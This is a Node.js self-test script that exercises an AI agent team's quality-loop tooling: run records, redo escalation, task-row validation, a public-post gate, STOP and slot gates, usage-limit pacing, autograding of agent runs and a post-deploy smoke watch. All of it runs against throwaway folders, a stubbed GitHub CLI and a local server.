#!/usr/bin/env node
// Self-test of the quality loop's scripts and the prompt size budgets (agent-team/quality.md "Selftest").
// The supervisor runs it every run and CI runs it through src/core/quality-selftest.test.ts. A script bug found
// anywhere first gets a failing case here, then the fix, so the same bug cannot come back.
// Everything runs on a throwaway state folder, never on real state or the network.
// Usage: node scripts/quality/selftest.mjs   (exit 1 on any failure; one line per case)
import { spawn, spawnSync } from 'node:child_process';
import { chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { ROOT } from './lib.mjs';

let fails = 0;
const ok = (name, cond, detail = '') => {
  console.log(`${cond ? 'ok  ' : 'FAIL'} ${name}${cond ? '' : `  -> ${String(detail).slice(0, 300)}`}`);
  if (!cond) fails++;
};
const T = mkdtempSync(join(tmpdir(), 'quality-selftest-'));
const STATE = join(T, 'state');
// Nothing here reads the owner's real snapshot, tick records or TASKS.md: every folder the scripts look at is a throwaway one.
process.env.ARCHESTACK_PROTECTED_DIR = join(T, 'cfg');
process.env.ARCHESTACK_PROPOSALS = join(T, 'proposals');
// A stub for `gh-archestack` (and a plain git for the throwaway repos): the propose path and the merge refusal run end to end without GitHub.
const GH_STUB = join(T, 'gh-stub.mjs');
const GH_LOG = join(T, 'gh.log');
const GH_STATE = join(T, 'gh-state.json');
writeFileSync(GH_STUB, String.raw`#!/usr/bin/env node
import { appendFileSync, existsSync, readFileSync, writeFileSync } from 'node:fs';
import { createHash } from 'node:crypto';
const a = process.argv.slice(2);
const input = a.includes('--input') ? readFileSync(0, 'utf8') : '';
appendFileSync(process.env.GH_LOG, JSON.stringify({ a, input }) + '\n');
const st = existsSync(process.env.GH_STATE) ? JSON.parse(readFileSync(process.env.GH_STATE, 'utf8')) : { refs: {}, prs: [], n: 0, files: {} };
const out = (x) => { writeFileSync(process.env.GH_STATE, JSON.stringify(st)); console.log(typeof x === 'string' ? x : JSON.stringify(x)); process.exit(0); };
const fail = (m) => { writeFileSync(process.env.GH_STATE, JSON.stringify(st)); console.error(m); process.exit(1); };
const val = (k) => a[a.indexOf(k) + 1];
if (a[0] === 'pr') {
  if (a[1] === 'list') out(st.prs.filter((p) => !a.includes('--head') || p.headRefName === val('--head')).map((p) => ({ createdAt: new Date().toISOString(), ...p })));
  if (a[1] === 'create') { const number = st.prs.length + 1; const url = 'https://github.com/o/r/pull/' + number; st.prs.push({ number, url, isDraft: a.includes('--draft'), headRefName: val('--head'), title: val('--title') }); out(url); }
  if (a[1] === 'edit') out('edited');
  if (a[1] === 'ready') { const p = st.prs.find((x) => String(x.number) === a[2]); if (p) p.isDraft = a.includes('--undo'); out('ok'); }
  if (a[1] === 'view') { const n = a.slice(2).find((x) => /^\d+$/.test(x)); const rk = a[a.indexOf('-R') + 1] + '#' + n; const sel = st.files[rk] ? rk : n; if (!sel || !st.files[sel]) fail('no such pull request'); out({ files: st.files[sel].map((path) => ({ path })), statusCheckRollup: (st.checks ?? {})[sel] ?? [], headRefName: (st.heads ?? {})[sel] ?? '', isDraft: (st.drafts ?? {})[sel] === true, commits: ((st.commitAge ?? {})[sel] != null) ? [{ committedDate: new Date(Date.now() - st.commitAge[sel] * 1000).toISOString() }] : [] }); }
}
fail('stub: unknown command ' + a.join(' '));
`);
chmodSync(GH_STUB, 0o755);
process.env.ARCHESTACK_GH = GH_STUB;
process.env.ARCHESTACK_GIT = 'git';
for (const k of ['AUTHOR', 'COMMITTER']) { process.env[`GIT_${k}_NAME`] = 'selftest'; process.env[`GIT_${k}_EMAIL`] = 'selftest@example.test'; } // commit-tree in the throwaway repos
process.env.GH_LOG = GH_LOG;
process.env.GH_STATE = GH_STATE;
mkdirSync(join(T, 'effroot'), { recursive: true });
const env = { ...process.env, AGENT_TEAM_QUALITY: STATE, AGENT_TEAM_LOCKS: join(T, 'locks'), QUALITY_OFFLINE: '1', TICK_STATE: join(T, 'tickeff'), ARCHESTACK_EFF_ROOT: join(T, 'effroot'), ARCHESTACK_IN_SELFTEST: '1', HQ_PAUSED: 'false', ARCHESTACK_JOB: '' /* a run inside a coordinator job carries its job id: a case must not inherit it (a hand claim would become a job claim) */ };
// Run from inside a routine session (a shift, the supervisor), the two session marks leaked into every child and 8 guard cases failed with
// nothing wrong in the guard (2026-11-20). The cases that need a mark set it themselves through `extra`.
delete env.ARCHESTACK_ROUTINE;
delete env.ARCHESTACK_AGENT;
const Q = join(ROOT, 'scripts/quality');
const node = (script, argv, input, extra = {}) => spawnSync('node', [join(Q, script), ...argv], { input, encoding: 'utf8', env: { ...env, ...extra } });
const q = (...argv) => node('quality.mjs', argv);
const jl = (f) => (existsSync(join(STATE, f)) ? readFileSync(join(STATE, f), 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)) : []);
const put = (f, recs) => {
  mkdirSync(join(STATE, f, '..'), { recursive: true });
  writeFileSync(join(STATE, f), recs.map((r) => JSON.stringify(r)).join('\n') + '\n');
};
const ago = (h) => new Date(Date.now() - h * 36e5).toISOString();
const COVERED = new Set();
const cover = (s) => COVERED.add(s);

// ---- quality.mjs: precheck, runs, redo loop limit, lessons, proposals, run files, rotation ----
cover('quality.mjs');
cover('lib.mjs');
ok('precheck: supervisor IDLE with no runs', /^IDLE/m.test(q('precheck', 'supervisor').stdout));
ok('run: recorded with tokens and calls', q('run', '--run-id', 'shift-s1@x', '--routine', 'shift', '--who', 'dev s1', '--item', 'T-1', '--did', 'found: a · did: b', '--links', 'https://github.com/your-org/ops/pull/1', '--tokens', '100 4000000 50', '--calls', '40').status === 0
  && jl('runs.jsonl')[0]?.calls === 40 && jl('runs.jsonl')[0]?.tokens?.cached === 4e6);
ok('run: "skipped:" counts as no-change', q('run', '--routine', 'shift', '--who', 'x', '--did', 'skipped: waits on the owner').status === 0 && jl('runs.jsonl')[1]?.result === 'no-change');
ok('run: a "skipped:" inside found, with a did:, still counts as a change', q('run', '--routine', 'shift', '--who', 'x', '--did', 'found: T-1; Studio skipped: CI jammed · did: shipped #1').status === 0 && jl('runs.jsonl')[2]?.result === 'done', jl('runs.jsonl')[2]?.result);
ok('precheck: supervisor JOBS after a run', /^JOBS grade:3/m.test(q('precheck', 'supervisor').stdout), q('precheck', 'supervisor').stdout);
const add = (sig) => q('redo', 'add', '--to', 'shift', '--sig', sig, '--found', 'f', '--fix', 'x', '--kind', 'live-check').stdout;
ok('redo: first miss opens round 1', /^OPENED R-\d{8}-1/.test(add('s1')));
ok('redo: same signature bumps to round 2', /^BUMPED R-\d{8}-1 round 2/.test(add('s1')));
ok('redo: round 3 escalates (loop limit)', /^ESCALATED R-\d{8}-1 round 3/.test(add('s1')));
const id2 = add('s2').match(/R-\d{8}-\d+/)?.[0];
ok('redo: done needs evidence', q('redo', 'done', id2).status === 2 && q('redo', 'done', id2, '--evidence', '#2').status === 0);
ok('redo: list shows only open items for the owner', !q('redo', 'list', '--to', 'shift').stdout.includes(id2) && q('redo', 'list', '--to', 'shift', '--all').stdout.includes(`${id2} · to shift · live-check · round 1 · done`));
ok('redo: reopen on a failed re-grade bumps the round', /BUMPED .* round 2/.test(q('redo', 'reopen', id2, '--why', 'still 404').stdout));
q('redo', 'close', id2);
ok('redo: a closed signature seen again escalates at once', /^ESCALATED/.test(add('s2')));

ok('redo: a signature already escalated is not opened again', /^STILL ESCALATED/.test(add('s2')) && /^STILL ESCALATED/.test(add('s1')));
ok('lesson: add, then seen twice asks for a gate', /L-1 added/.test(q('lesson', 'add', '--role', 'dev', '--sig', 'l1', '--what', 'w', '--rule', 'r').stdout)
  && /seen 2 · NEEDS A MACHINE GATE/.test(q('lesson', 'add', '--role', 'dev', '--sig', 'l1', '--what', 'w', '--rule', 'r').stdout));
ok('lesson: debt listed until gated', /L-1/.test(q('lesson', 'list', '--debt').stdout) && q('lesson', 'gate', 'L-1', 'scripts/harness-check.mjs').status === 0 && /none/.test(q('lesson', 'list', '--debt').stdout));
ok('proposal: a fresh bet waits 7 days', q('proposal', 'add', 'abc1234', 'eff_prompt_kb', 'down', 'h').status === 0 && /^WAIT abc1234/m.test(q('proposal', 'check').stdout));
put('runs.jsonl', [
  ...[12, 11, 10].map((d) => ({ at: ago(24 * d), routine: 'shift', result: 'done', tokens: { in: 1, cached: 5e6 }, calls: 50 })),
  ...[6, 5, 4].map((d) => ({ at: ago(24 * d), routine: 'shift', result: 'done', tokens: { in: 1, cached: 3e6 }, calls: 30 })),
]);
put('proposals.jsonl', [{ at: ago(24 * 8), commit: 'good', since: ago(24 * 8), metric: 'tokens_per_run', direction: 'down', hypothesis: 'h', status: 'open' },
  { at: ago(24 * 8), commit: 'bad', since: ago(24 * 8), metric: 'calls_per_run', direction: 'up', hypothesis: 'h', status: 'open' }]);
const pc = q('proposal', 'check').stdout;
ok('proposal: kept when the number moved the right way', /^KEEP good tokens_per_run/m.test(pc), pc);
ok('proposal: revert when it moved the wrong way', /^REVERT bad calls_per_run/m.test(pc), pc);
ok('cost: median calls of working runs', /runs 6 · median calls 30/.test(q('cost').stdout), q('cost').stdout);
ok('runfile: 31 lines refused, 30 written', node('quality.mjs', ['runfile', '--routine', 'supervisor', '-'], Array(31).fill('l').join('\n')).status === 2
  && node('quality.mjs', ['runfile', '--routine', 'supervisor', '-'], Array(30).fill('l').join('\n')).status === 0);
put('grades.jsonl', [{ at: ago(24 * 40), pass: 1, miss: 0 }, { at: ago(1), pass: 2, miss: 1, categories: { 'live-check': 1 } }]);
ok('rotate: lines older than 35 days go to archive/', q('rotate').status === 0 && jl('grades.jsonl').length === 1 && readdirSync(join(STATE, 'archive')).length === 1);

// ---- status.mjs: the one-page STATUS.md and the weekly metrics ----
cover('status.mjs');
const st = node('status.mjs', ['--weekly']);
const status = existsSync(join(STATE, 'STATUS.md')) ? readFileSync(join(STATE, 'STATUS.md'), 'utf8') : '';
ok('status: builds with stuck items, escalations first', st.status === 0 && /escalated \(the owner\)/.test(status) && /## Trend/.test(status), st.stderr || status.slice(0, 200));
ok('status: misses ranked by kind and lesson gate share', /Misses by kind.*live-check 1/.test(status) && /1 with a machine gate \(100%\)/.test(status));
const weekly = readdirSync(join(STATE, 'metrics')).map((f) => readFileSync(join(STATE, 'metrics', f), 'utf8'));
ok('status: weekly metrics at most 25 lines', weekly.length === 1 && weekly[0].split('\n').length <= 25);

// ---- task.mjs: the task standard of TASKS.md rows and inbox lines ----
cover('task.mjs');
const { taskErrors } = await import(join(Q, 'task.mjs'));
const good = '- [ ] **T-400 [Agent-Team] x** · normal · role: dev · metric: visits · problem: p · fix: f · done when: (1) a; (2) b; (3) c';
ok('task: a good row passes', taskErrors(good).length === 0, taskErrors(good));
ok('task: 2 checks refused', taskErrors(good.replace('; (3) c', '')).some((e) => /2 "\(n\)" checks/.test(e)));
ok('task: 6 checks refused', taskErrors(good + '; (4) d; (5) e; (6) f').length === 1);
ok('task: over 2000 chars refused', taskErrors(good + 'x'.repeat(2000)).some((e) => /max 2000/.test(e)));
ok('task: owner must be an agent role', taskErrors(good.replace('role: dev', 'role: owner')).length === 1);
ok('task: problem and fix required', taskErrors(good.replace('problem: p · fix: f · ', '')).length === 2);
const tasksFile = join(T, 'TASKS.md');
writeFileSync(tasksFile, `- [ ] **T-200 old row** · anything\n${good}\n- [ ] **T-401 bad** · metric: x\n`);
const tc = node('task.mjs', ['check', tasksFile]);
ok('task: check fails only rows from T-379 on', tc.status === 1 && /T-401/.test(tc.stderr) && !/T-200|T-400/.test(tc.stderr), tc.stderr);
ok('task: add refuses a row below the standard', node('task.mjs', ['add', '--section', '## 8.', '--title', 't', '--role', 'dev', '--metric', 'm', '--problem', 'p', '--fix', 'f', '--done', '(1) a', '--dry-run']).status === 1);

// ---- outward.mjs: the gate for what Archestack says in public ----
cover('outward.mjs');
const post = (text, key = 'x:a', extra = []) => node('outward.mjs', ['--channel', 'x', '--key', key, ...extra, '-'], text).status;
ok('outward: a plain fact post passes', post('open notebook listens on every interface by default, so lock it to localhost.\nhttps://archestack.com/') === 0);
ok('outward: the same key twice a day refused', post('another fact about ports and defaults today.') === 4);
ok('outward: the same text in a week refused', post('open notebook listens on every interface by default, so lock it to localhost.\nhttps://archestack.com/', 'x:b') === 4);
ok('outward: private repo link refused', post('see github.com/your-org/ops for more', 'x:c') === 5);
ok('outward: "AI finds the tools" refused', post('our AI checks every repo for you', 'x:d') === 6);
ok('outward: hype word refused', post('unlock your homelab with this', 'x:e') === 7);
ok('outward: "!" refused on X', post('this default bites!', 'x:f') === 7);
ok('outward: over 280 weighted chars refused', post('a '.repeat(150), 'x:g') === 8);
mkdirSync(STATE, { recursive: true });
writeFileSync(join(STATE, 'STOP'), '');
ok('outward: STOP refuses everything', post('fine text here', 'x:h') === 3);
ok('precheck: STOP stops the supervisor', /^STOP/.test(q('precheck', 'supervisor').stdout));

// ---- agent-team-gate.sh precheck: STOP, FULL, GO (no git, no network) ----
cover('agent-team-gate.sh');
const gate = (a) => spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), a], { encoding: 'utf8', env: { ...env, GATE_TEST: '1' } }).stdout;
ok('gate: STOP file pauses the shift', /^STOP/.test(gate('precheck')) && /^STOP/.test(gate('start')));
rmSync(join(STATE, 'STOP'));
ok('gate: GO with free slots', /^GO \(0 of 3/.test(gate('precheck')));
for (const n of [1, 2, 3]) mkdirSync(join(T, 'locks', `slot-${n}`), { recursive: true });
ok('gate: FULL with 3 live slots, ages logged for the audit', /^FULL/.test(gate('precheck')) && jl('prechecks.jsonl').some((d) => d.decision === 'FULL' && d.slot_ages === '0,0,0'));

// agent-team-pace.mjs --seat: a tick has no usage tool, the gate reads the seat from the content runner's records
const seatDir = join(T, 'runner-runs');
mkdirSync(seatDir, { recursive: true });
const seatRec = (at, u, resetsAt) => JSON.stringify({ at, job: 'write-entry', seat: { five_hour: { utilization: 0.2, resetsAt }, seven_day: { utilization: u, resetsAt } } });
writeFileSync(join(seatDir, 'write-entry.ndjson'), `${seatRec('2026-11-19T10:00:00Z', 0.5, 1795572000)}\n{"at":"2026-11-19T12:00:00Z","job":"gate"}\n${seatRec('2026-11-19T11:00:00Z', 0.99, 1795572000)}\n`);
const pace = (now, dir = seatDir) => spawnSync('node', [join(ROOT, 'scripts/agent-team-pace.mjs'), '--seat', dir], { encoding: 'utf8', env: { ...process.env, PACE_NOW: String(now) } });
ok('pace --seat: newest reading full and not reset → REST; after the reset → GO; no records → exit 2',
  /^REST week 99%/.test(pace(1795572000e3 - 1).stdout) && /^GO week 99%/.test(pace(1795572000e3 + 1).stdout) && pace(0, join(T, 'none')).status === 2);

// agent-team-pace.mjs --limit-log (R-20261123-8): the seat says "You've hit your weekly limit · resets …" in a session's own log; the gate
// used to start a 3-minute session every tick until then (25 sessions, 48% no-op). A newest log that is only that message stops the tick.
const { utimesSync } = await import('node:fs');
const tickRuns = join(T, 'tick-runs');
mkdirSync(tickRuns, { recursive: true });
const limitLog = (name, text, iso) => { writeFileSync(join(tickRuns, name), text); utimesSync(join(tickRuns, name), new Date(iso), new Date(iso)); };
const limited = (now, dir = tickRuns) => spawnSync('node', [join(ROOT, 'scripts/agent-team-pace.mjs'), '--limit-log', dir], { encoding: 'utf8', env: { ...process.env, PACE_NOW: String(now) } });
limitLog('2026-11-23T1707-archestack-autopilot-20m-203a3bd0.log', "You've hit your weekly limit · resets Nov 25 at 9am (Asia/Saigon)\n", '2026-11-23T10:07:00Z');
const resetAt = Date.parse('2026-11-25T02:00:00Z');
ok('pace --limit-log: a newest log that is the weekly-limit message → REST until its reset (9am Saigon), then GO',
  /^REST seat limit/.test(limited(resetAt - 1).stdout) && /^GO/.test(limited(resetAt + 1).stdout), limited(resetAt - 1).stdout + limited(resetAt + 1).stdout);
limitLog('2026-11-23T1807-archestack-autopilot-20m-29b96a9f.log', "You've hit your session limit · resets 3pm (Asia/Saigon)\n", '2026-11-23T11:07:00Z');
ok('pace --limit-log: a session-limit message without a date resets at the next 3pm in its zone', /^REST/.test(limited(Date.parse('2026-11-24T07:59:00Z') - 1).stdout) && /^GO/.test(limited(Date.parse('2026-11-24T08:00:00Z') + 1).stdout));
limitLog('2026-11-23T1907-archestack-autopilot-20m-aaaa1111.log', 'OK slot=1 done\nAdvanced: E2\n', '2026-11-23T12:07:00Z');
ok('pace --limit-log: a later session that ran normally proves the limit is gone → GO', /^GO/.test(limited(resetAt - 1).stdout));
limitLog('2026-11-23T2007-archestack-autopilot-20m-bbbb2222.log', `${'worked on a note about "You\'ve hit your weekly limit · resets Nov 25 at 9am (Asia/Saigon)" '.repeat(12)}\n`, '2026-11-23T13:07:00Z');
ok('pace --limit-log: a long work log that only quotes the phrase is not a limit', /^GO/.test(limited(resetAt - 1).stdout));
limitLog('2026-11-23T2107-archestack-autopilot-20m-cccc3333.log', "You've hit your weekly limit · resets sometime soon\n", '2026-11-23T14:07:00Z');
ok('pace --limit-log: an unreadable reset time holds one hour from the log, not forever', /^REST/.test(limited(Date.parse('2026-11-23T15:00:00Z')).stdout) && /^GO/.test(limited(Date.parse('2026-11-23T15:08:00Z')).stdout));
const nowLimit = join(T, 'tick-runs-now');
mkdirSync(nowLimit, { recursive: true });
writeFileSync(join(nowLimit, `${new Date().toISOString().slice(0, 10)}T0000-archestack-autopilot-20m-dddd4444.log`), "You've hit your weekly limit · resets 11:59pm (Asia/Saigon)\n");
const preLim = spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), 'precheck'], { encoding: 'utf8', env: { ...env, GATE_TEST: '1', TICK_RUNS: nowLimit } }).stdout;
ok('gate: precheck stops with STOP (no session) while the seat limit holds, before the FULL check', /^STOP .*limit/.test(preLim) && jl('prechecks.jsonl').some((d) => d.decision === 'STOP' && /limit/.test(d.reason ?? '')), preLim);

// ---- autograde.mjs: the machine part of the supervisor's grading ----
cover('autograde.mjs');
const { formatMiss, costMiss, liveCheckUrl, smokeMiss, liveDeferred, isRedoItem, isUnreported, redChecks, smokeCharged, showsRenderBug } = await import(join(Q, 'autograde.mjs'));
ok('autograde: gate-bypass judges the latest run of each check, not an old red one re-run green (#1154)',
  redChecks([{ name: 'protected-paths', conclusion: 'FAILURE', completedAt: '2026-11-21T06:51:43Z' }, { name: 'check', conclusion: 'CANCELLED', completedAt: '2026-11-21T07:06:39Z' }, { name: 'check', conclusion: 'SUCCESS', completedAt: '2026-11-21T10:43:28Z' }, { name: 'protected-paths', conclusion: 'SUCCESS', completedAt: '2026-11-21T10:06:31Z' }]).length === 0
  && redChecks([{ name: 'check', conclusion: 'SUCCESS', completedAt: '2026-11-21T10:00:00Z' }, { name: 'check', conclusion: 'FAILURE', completedAt: '2026-11-21T11:00:00Z' }]).length === 1
  && redChecks(undefined).length === 0);
ok('autograde: a check that started after the merge (branch build of a deleted PR branch) is not a gate-bypass (R-20261125-8, studio#693)',
  redChecks([{ name: 'check', conclusion: 'SUCCESS', startedAt: '2026-11-25T05:48:52Z', completedAt: '2026-11-25T06:01:26Z' }, { name: 'Workers Builds: archestack-studio', conclusion: 'FAILURE', startedAt: '2026-11-25T05:49:07Z', completedAt: '2026-11-25T05:49:07Z' }], '2026-11-25T05:49:00Z').length === 0
  && redChecks([{ name: 'Workers Builds: archestack-studio', conclusion: 'FAILURE', startedAt: '2026-11-25T05:40:00Z', completedAt: '2026-11-25T05:41:00Z' }], '2026-11-25T05:49:00Z').length === 1);
ok('autograde: hidden check passes the English "undefined behavior" in an issue title, still fails a bare undefined/NaN (R-20261126-2)', !showsRenderBug('openvino cause undefined behavior in x') && !showsRenderBug('Undefined behaviour') && showsRenderBug('Stars undefined') && showsRenderBug('Price: NaN') && showsRenderBug('undefined behavior undefined'));
{
  const { visibleText } = await import(join(Q, 'lib.mjs'));
  const page = (inner) => `<html><body>${inner}</body></html>`;
  const bad = (inner) => showsRenderBug(visibleText(page(inner)));
  ok('autograde: NaN in a script, in a quoted attribute and in a listed repo issue title passes; a bare NaN or undefined in our own text still fails (R-20261129-19)',
    !bad('<script>const n = parseInt(x) ? 1 : NaN ; if (d !== undefined) {}</script>')
    && !bad('<button onclick="a > b ? NaN : undefined">go</button>')
    && !bad('<a href="https://github.com/x/y/issues/1" target="_blank">[Bug]: returns NaN or silently disables ↗</a>')
    && bad('<p>Stars NaN</p>') && bad('<a href="/best-of-ai/">undefined</a>') && bad('<a href="https://archestack.com/x/">NaN</a>') && bad('<span>[object Object]</span>'));
}
ok('autograde: the prose "an empty-list NaN bug" passes, a bare NaN value still fails (R-20261203-16)', !showsRenderBug('the page shows an empty-list NaN bug and more') && !showsRenderBug('guard against NaN errors here') && showsRenderBug('Stars NaN') && showsRenderBug('NaN bug NaN'));
ok('autograde: report format', formatMiss({ did: 'found: T-1 · did: x' }) === null && formatMiss({ did: 'fixed it' }) !== null);
ok('autograde: cost limits', costMiss({ calls: 151 }) !== null && costMiss({ calls: 40, tokens: { in: 1, cached: 50e6 } }) !== null && costMiss({ calls: 121, tokens: { in: 174226, cached: 18020989, out: 67235 } }) === null);
put('runs.jsonl', [{ at: ago(1), run_id: 'r1', routine: 'shift', who: 'dev s1', item: 'T-9', did: 'did it', links: [], result: 'done', calls: 200 }]);
put('prechecks.jsonl', [{ at: ago(0.5), routine: 'shift', decision: 'FULL', slot_ages: '30,200,10' }]);
const ag = node('autograde.mjs', ['--apply', '--hidden', 'false', '--since', ago(2)]);
ok('autograde: owner-session is not graded on shift cost', costMiss({ who: 'owner-session', calls: 400, tokens: { in: 1, cached: 33e6 } }) === null && costMiss({ who: 'dev s1', calls: 40, tokens: { in: 1, cached: 50e6 } }) !== null);
ok('autograde: a report labelled "claude" (the owner\'s interactive Claude session) is not graded on shift cost; "claudette" still is (R-20261129-16)', costMiss({ who: 'claude', calls: 229, tokens: { in: 360309, cached: 38643313, out: 146427 } }) === null && costMiss({ who: 'claudette', calls: 400 }) !== null);
ok('autograde: a report labelled plain "owner" is not graded on shift cost either; "kendall" still is (R-20261129-2)', costMiss({ who: 'owner', calls: 218, tokens: { in: 296371, cached: 53072081, out: 100929 } }) === null && costMiss({ who: 'kendall', calls: 400 }) !== null);
put('runs.jsonl', [{ at: ago(0.2), run_id: 'r2', routine: 'shift', who: 'dev s1', item: 'Redo R-20261113-6 smoke', did: 'found: x · did: y', links: [], result: 'done', calls: 10 }]);
const ag2 = node('autograde.mjs', ['--apply', '--hidden', 'false', '--since', ago(0.5)]);
ok('autograde: a redo closed with no code change is not an evidence miss', !/evidence/.test(ag2.stdout), ag2.stdout + ag2.stderr);
ok('autograde: redo work named R-20261119-NN is exempt from names-no-PR like Redo R-… (R-20261119-19)', isRedoItem('R-20261119-15 rising 404') && isRedoItem('Redo R-4 x') && !isRedoItem('T-9 R-1') && !isRedoItem(undefined));
ok('autograde: a coordinator job named "redo R-…" / "redo-severe R-…" is redo work, and a "<role> unreported" run is not a names-no-PR miss (R-20261130-26, -27)', isRedoItem('redo R-20261130-9 @hq') && isRedoItem('redo-severe R-20261130-21 @hq') && !isRedoItem('T-9 redo R-1') && isUnreported('shift unreported') && !isUnreported('dev s1') && !isUnreported(undefined));

ok('autograde: misses become redo items and a grade line', /report-format/.test(ag.stdout) && /cost: 200 tool calls/.test(ag.stdout) && /evidence/.test(ag.stdout) && jl('grades.jsonl').at(-1)?.by === 'autograde', ag.stdout + ag.stderr);
ok('autograde: a FULL that counted a dead slot is a script finding', /script: shift precheck said FULL/.test(ag.stdout));
ok('autograde: npmjs.com/package/* rewrites to registry.npmjs.org (R-20261117-3)',
  liveCheckUrl('https://www.npmjs.com/package/@archestack/ship-check') === 'https://registry.npmjs.org/@archestack%2Fship-check' &&
  liveCheckUrl('https://www.npmjs.com/package/vitest') === 'https://registry.npmjs.org/vitest' &&
  liveCheckUrl('https://archestack.com/') === 'https://archestack.com/');

const pg = { repo: 'hq', state: 'MERGED', files: ['site/src/pages/x.astro'] };
ok('autograde: no-smoke when the run adds no scenario', smokeMiss([pg]) !== null);
ok('autograde: a smoke scenario in a second PR of the same run is not a no-smoke miss (R-20261119-7)', smokeMiss([pg, { repo: 'hq', state: 'MERGED', files: ['agent-team/smoke.json'] }]) === null);
ok('autograde: a PR already charged no-smoke is not charged again to a run that cites it (R-20261122-20)',
  smokeCharged([{ op: 'open', kind: 'no-smoke', found: 'ops s1: #1152 changed what visitors see and added no smoke scenario' }], 'hq', 1152)
  && !smokeCharged([{ op: 'open', kind: 'no-smoke', found: 'x: #1152 changed what visitors see and added no smoke scenario' }], 'hq', 1153)
  && !smokeCharged([], 'hq', 1152));
ok('autograde: "live after the next refresh" excuses a 404 (R-20261119-8)', liveDeferred({ did: 'page is live after the next refresh' }) && !liveDeferred({ did: 'shipped' }));

// ---- watch.mjs: post-deploy watch and the smoke suite, against a local server ----
cover('watch.mjs');
const srv = createServer((req, res) => {
  res.writeHead(req.url === '/gone' ? 500 : 200, { 'content-type': 'text/html' });
  res.end(req.url === '/bad' ? '<title>x</title><p>Price: undefined</p>' : '<title>Home</title><p>hello</p>');
}).listen(0);
await new Promise((r) => srv.on('listening', r));
const base = `http://127.0.0.1:${srv.address().port}`;
// check-links.mjs: the report gate refuses a page link that answers 4xx/5xx (R-20261119-13, -15)
cover('check-links.mjs');
// async spawn: the local server answers from this process, so a sync spawn would deadlock
const links = (did, ...l) => new Promise((res) => {
  const p = spawn('node', [join(Q, 'check-links.mjs'), did, ...l]);
  let out = ''; p.stdout.on('data', (d) => (out += d)); p.on('close', (code) => res({ status: code, stdout: out }));
});
const dead = await links('found: x · did: y', `${base}/gone`);
ok('check-links: a dead page link is refused, a live one and a PR link pass',
  dead.status === 1 && /gone answers 500/.test(dead.stdout) && (await links('found: x · did: y', `${base}/`, 'https://github.com/your-org/ops/pull/1')).status === 0, dead.stdout);
ok('check-links: an unreachable host passes (autograde checks it later)', (await links('found: x · did: y', 'http://127.0.0.1:1/')).status === 0);
const smoke = join(T, 'smoke.json');
writeFileSync(smoke, JSON.stringify({ scenarios: [{ id: 'home', target: 'site', path: '/', contains: ['Home'] }, { id: 'bad', target: 'site', path: '/bad' }, { id: 'gone', target: 'site', path: '/gone', severe: true }] }));
// async spawn: the local server answers from this process, so a sync spawn would deadlock
const w = (argv) => new Promise((res) => {
  const p = spawn('node', [join(Q, 'watch.mjs'), ...argv], { env: { ...env, SITE_URL: base, SMOKE_FILE: smoke } });
  let out = '';
  p.stdout.on('data', (d) => (out += d));
  p.on('close', (code) => res({ code, out }));
});
const sm = await w(['smoke']);
ok('watch: smoke passes a good page, catches "undefined" and a 500', sm.code === 1 && /ok {3}site home/.test(sm.out) && /FAIL site bad -> shows "undefined"/.test(sm.out) && /FAIL site gone -> status 500/.test(sm.out), sm.out);
put('watches.jsonl', [{ at: ago(2), op: 'add', id: 'site:abc', target: 'site', sha: 'abc', run_id: 'shift-s1@x', what: 'test' }]);
const due = await w(['due']);
ok('watch: +1 h check runs and opens a severe redo item for the shipper', /watch site:abc \+1 h: FINDING SEVERE/.test(due.out)
  && q('redo', 'list', '--to', 'shift').stdout.includes('SEVERE'), due.out);
ok('watch: a check runs once', /nothing due/.test((await w(['due'])).out));
// R-20261116-1: site live=false at check 1 alone (smoke passing) must NOT be a finding — the site deploys on a schedule
// (01:30/13:30 UTC), so a fresh merge often won't deploy within 1 h. At check 2 (+24 h) it must be SEVERE.
const bin = join(T, 'bin');
mkdirSync(bin, { recursive: true });
writeFileSync(join(bin, 'gh-archestack'), '#!/bin/sh\necho "[]"', { mode: 0o755 });
const noOffline = { ...env, QUALITY_OFFLINE: '', PATH: `${bin}:${process.env.PATH ?? ''}` };
const smokePass = join(T, 'smoke-pass.json');
writeFileSync(smokePass, JSON.stringify({ scenarios: [{ id: 'hp', target: 'site', path: '/', contains: ['Home'] }] }));
const wp = (argv) => new Promise((res) => {
  const p = spawn('node', [join(Q, 'watch.mjs'), ...argv], { env: { ...noOffline, SITE_URL: base, SMOKE_FILE: smokePass } });
  let out = ''; p.stdout.on('data', (d) => (out += d)); p.on('close', (code) => res({ code, out }));
});
put('watches.jsonl', [{ at: ago(2), op: 'add', id: 'site:def', target: 'site', sha: 'def', run_id: 'shift-s1@x', what: '' }]);
const dueR1 = await wp(['due']);
ok('watch: live=false at check 1 alone (smoke pass) is not a finding (R-20261116-1)', /watch site:def \+1 h: ok/.test(dueR1.out), dueR1.out);
put('watches.jsonl', [{ at: ago(26), op: 'add', id: 'site:ghi', target: 'site', sha: 'ghi', run_id: 'shift-s1@x', what: '' }, { at: ago(25), op: 'check', id: 'site:ghi', n: 1, live: false, failed: [], run_id: null }]);
const dueR2 = await wp(['due']);
ok('watch: live=false at check 2 alone (smoke pass) is a severe finding (R-20261116-1)', /watch site:ghi \+24 h: FINDING SEVERE/.test(dueR2.out), dueR2.out);
srv.close();
const scen = JSON.parse(readFileSync(join(ROOT, 'agent-team/smoke.json'), 'utf8')).scenarios;
// studioLive: a failed build superseded by a green newer main commit is live (R-20261115-1 false SEVERE)
const { studioLive, idsAt } = await import(join(Q, 'watch.mjs'));
// R-20261120-4: a watch runs only the scenarios its own sha had; an unknown sha runs all (null)
// no .git (the scratch export `protected.mjs propose` runs the selftest in) has no shas to read: the case needs a checkout
ok('watch: idsAt reads the scenario ids at a sha, null for an unknown sha', !existsSync(join(ROOT, '.git')) || (idsAt('HEAD')?.has('site-home') !== undefined && idsAt('HEAD') instanceof Set && idsAt('0000000') === null));
const fake = (runs, head, cmp) => (argv) => {
  const u = argv[1];
  if (u.endsWith('/commits/main')) return head;
  if (u.includes('/compare/')) return cmp;
  const sha = u.split('/commits/')[1]?.split('/')[0];
  return JSON.stringify(runs[sha] ?? []);
};
ok('watch: studioLive own green build is live', studioLive('a', fake({ a: ['success', 'success'] }, 'a', '')) === true);
